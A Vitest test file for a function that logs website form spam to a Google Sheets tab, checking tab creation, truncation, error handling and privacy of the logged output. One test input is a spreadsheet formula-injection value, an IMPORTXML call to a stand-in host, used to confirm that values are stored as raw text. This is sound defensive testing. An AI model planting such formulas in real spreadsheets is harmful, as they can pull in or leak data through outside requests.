import { beforeEach, describe, expect, it, vi } from 'vitest'

const append = vi.hoisted(() => vi.fn())
const batchUpdate = vi.hoisted(() => vi.fn())
vi.mock('googleapis', () => ({
  google: {
    auth: { GoogleAuth: vi.fn(function () {}) },
    sheets: vi.fn().mockReturnValue({ spreadsheets: { batchUpdate, values: { append } } }),
  },
}))

import { saveSpam } from './spam-log'

const headers = new Headers({
  referer: 'https://www.brazusa.com/clean',
  'user-agent': 'Bot/1.0',
  'accept-language': 'en-US',
  'x-vercel-ip-city': 'S%C3%A3o%20Paulo',
  'x-vercel-ip-country': 'BR',
})
const body = { name: 'Ad', contact: 'ad@spam.example', notes: '=IMPORTXML("http://spam.example")', website: 'http://spam.example' }
const row = (call = 0): string[] => append.mock.calls[call][0].requestBody.values[0]

describe('saveSpam', () => {
  beforeEach(() => {
    append.mockReset().mockResolvedValue({})
    batchUpdate.mockReset().mockResolvedValue({})
    vi.spyOn(console, 'error').mockImplementation(() => {})
    vi.stubEnv('GOOGLE_SERVICE_ACCOUNT_KEY', Buffer.from('{}').toString('base64'))
  })

  it('writes the request to its own tab, with the visit', async () => {
    await saveSpam('quote', body, headers)
    expect(append.mock.calls[0][0].range).toBe('Form spam!A1')
    expect(row()).toEqual(expect.arrayContaining(['quote', 'https://www.brazusa.com/clean', 'Ad', 'ad@spam.example', 'http://spam.example', 'S\u00e3o Paulo, BR', 'Bot/1.0']))
    expect(row().at(-1)).toContain('"notes"')
  })
  it('stores text as text, so a bot cannot plant a working formula', async () => {
    await saveSpam('quote', body, headers)
    expect(append.mock.calls[0][0].valueInputOption).toBe('RAW')
  })
  it('makes the tab the first time, then saves', async () => {
    append.mockRejectedValueOnce(new Error('Unable to parse range: Form spam!A1'))
    await saveSpam('hub', body, headers)
    expect(batchUpdate).toHaveBeenCalledTimes(1)
    expect(row(1)[0]).toBe('Saved at (Boston)')
    expect(row(2)[1]).toBe('hub')
  })
  it('cuts huge text short', async () => {
    await saveSpam('quote', { ...body, notes: 'x'.repeat(100_000) }, headers)
    expect(Math.max(...row().map((cell) => cell.length))).toBeLessThanOrEqual(5000)
  })
  it('never throws, and keeps what was sent out of the log', async () => {
    append.mockRejectedValue(new Error('Sheets down'))
    await expect(saveSpam('quote', body, headers)).resolves.toBeUndefined()
    expect(JSON.stringify(vi.mocked(console.error).mock.calls)).not.toContain('ad@spam.example')
  })
})
